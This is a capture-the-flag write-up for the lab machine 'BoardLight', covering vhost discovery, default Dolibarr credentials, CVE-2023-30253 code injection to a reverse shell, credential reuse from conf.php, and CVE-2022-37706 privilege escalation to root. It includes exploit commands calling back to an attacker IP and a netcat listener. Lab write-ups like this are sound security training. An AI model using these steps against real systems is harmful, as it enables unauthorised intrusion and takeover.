# BoardLight

![BoardLight](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Linux (Ubuntu) |
| **Difficulty** | Easy |
| **IP** | 10.129.231.37 |
| **Date** | 2026-12-09 |

Only SSH and HTTP are exposed. The web root advertises the domain `board.htb` in its footer, and virtual-host fuzzing reveals the subdomain `crm.board.htb`, running **Dolibarr 17.0.0**. The default credentials `admin:admin` work, and this version is vulnerable to **CVE-2023-30253**, an authenticated PHP code-injection that yields a reverse shell as `www-data`. Dolibarr's `conf.php` stores the database password in plaintext, which is reused for the system user `larissa` over SSH for the user flag. On the box, the `enlightenment` desktop ships a SUID helper at version **0.23.1**, vulnerable to **CVE-2022-37706**, which is exploited for a root shell.

> **Attack path:** `board.htb` leaked in page footer → vhost fuzzing finds `crm.board.htb` = Dolibarr **17.0.0** → default creds `admin:admin` → authenticated code injection (**CVE-2023-30253**) → reverse shell as `www-data` → DB password in `conf.php` reused for `larissa` → SSH `larissa` → Enlightenment **0.23.1** SUID (**CVE-2022-37706**) → root

## Enumeration

```bash
nmap -sS --open -Pn -p- -T5 10.129.231.37
nmap -sVC --open -Pn -p 22,80 10.129.231.37
```

![nmap scan](images/nmap.jpg)

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.2p1 (Ubuntu) |
| 80 | HTTP | Apache httpd 2.4.41 (Ubuntu) |

The website is a corporate "Board" template. Directory brute-forcing turns up nothing useful, but the page footer discloses the domain **board.htb**:

![board.htb in the page footer](images/footer-domain.jpg)

```
10.129.231.37   board.htb
```

Browsing by hostname shows the same content, which points to a virtual host. After calibrating the filter on the default response size (`15949`), `ffuf` fuzzes the `Host` header and finds the **crm** subdomain:

```bash
ffuf -u http://board.htb -H "Host: FUZZ.board.htb" \
     -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
     -fs 15949
```

![ffuf finds the crm subdomain](images/ffuf-vhost.jpg)

```
10.129.231.37   board.htb crm.board.htb
```

`crm.board.htb` serves a **Dolibarr 17.0.0** login page (version shown above the login form), and the default credentials **`admin:admin`** are accepted:

![Dolibarr 17.0.0 login page](images/dolibarr-login.jpg)

![logged in as admin to Dolibarr](images/dolibarr-dashboard.jpg)

## Exploitation / Foothold

### CVE-2023-30253 — Dolibarr authenticated code injection

Dolibarr ≤ 17.0.0 lets an authenticated user inject PHP into a website page. Lowercase `<?php` tags are filtered, but the check is case-sensitive, so uppercase `<?PHP` bypasses it and the code executes — resulting in remote code execution. A public PoC ([Rubikcuv5](https://github.com/nikn0laty/Exploit-for-Dolibarr-17.0.0-CVE-2023-30253)) automates login, page creation and the reverse shell:

```bash
python3 -m venv .venv && source .venv/bin/activate
pip3 install -r requirements.txt

PWNLIB_NOTERM=1 python3 CVE-2023-30253.py \
    --url http://crm.board.htb -u admin -p admin -r 10.10.15.251 5454
```

![CVE-2023-30253 exploit logs in and triggers the payload](images/exploit.jpg)

With a listener running, the injected command (`mkfifo` reverse shell) connects back as the web user:

```bash
nc -lvnp 5454
```

![reverse shell as www-data](images/reverse-shell.jpg)

The shell lands as `www-data`.

### Credentials in conf.php

Dolibarr keeps its configuration — including the database password in cleartext — in `conf.php`:

```bash
cat /var/www/html/crm.board.htb/htdocs/conf/conf.php
```

![database credentials in conf.php](images/db-creds.jpg)

```php
$dolibarr_main_db_user='dolibarrowner';
$dolibarr_main_db_pass='serverfun2$2023!!';
```

The MySQL database holds nothing of interest, but the password is reused by the system user **`larissa`**. It authenticates over SSH for the user flag:

```bash
ssh larissa@10.129.231.37      # password: serverfun2$2023!!
cat ~/user.txt
```

![SSH as larissa and the user flag](images/user-flag.jpg)

## Privilege Escalation

### CVE-2022-37706 — Enlightenment SUID LPE

`larissa` has no `sudo` rights, but a search for SUID binaries shows the **Enlightenment** window manager's helpers installed:

```bash
find / -perm -4000 -type f 2>/dev/null
# ...
# /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys
enlightenment --version        # Version: 0.23.1
```

![SUID enlightenment_sys and version 0.23.1](images/suid-enlightenment.jpg)

Enlightenment 0.23.1 is affected by **CVE-2022-37706**: `enlightenment_sys` mishandles mount paths containing `/dev/../`, allowing a crafted `mount` call to run as root. A public PoC ([MaherAzzouzi](https://github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit)) builds the payload and pops a root shell:

```bash
chmod +x exploit.sh
./exploit.sh
# [+] Vulnerable SUID binary found!
# [+] Enjoy the root shell :)
whoami                         # root
cat /root/root.txt
```

![root shell and root flag via CVE-2022-37706](images/root-flag.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `/home/larissa/user.txt` |
| Root | `/root/root.txt` |

> Flag values are not published.

## Conclusion & Lessons Learned

- **Footers and metadata leak scope.** The real hostname sat in the page footer; adding it to `/etc/hosts` and fuzzing the `Host` header exposed the `crm` vhost that held the actual attack surface.
- **Default credentials are still everywhere.** `admin:admin` on an internet-facing CRM turned a patch-level CVE into a one-shot foothold.
- **Case-sensitive filters are not filters.** CVE-2023-30253 bypasses the `<?php` block simply by using `<?PHP`; denylists that ignore case fail open.
- **Config files hoard secrets, and passwords get reused.** The cleartext DB password in `conf.php` was reused for a real system account — always check config files and test credential reuse against SSH.
- **Keep desktop packages off servers.** A graphical window manager (Enlightenment) with a vulnerable SUID helper had no business on a headless box and handed over root.
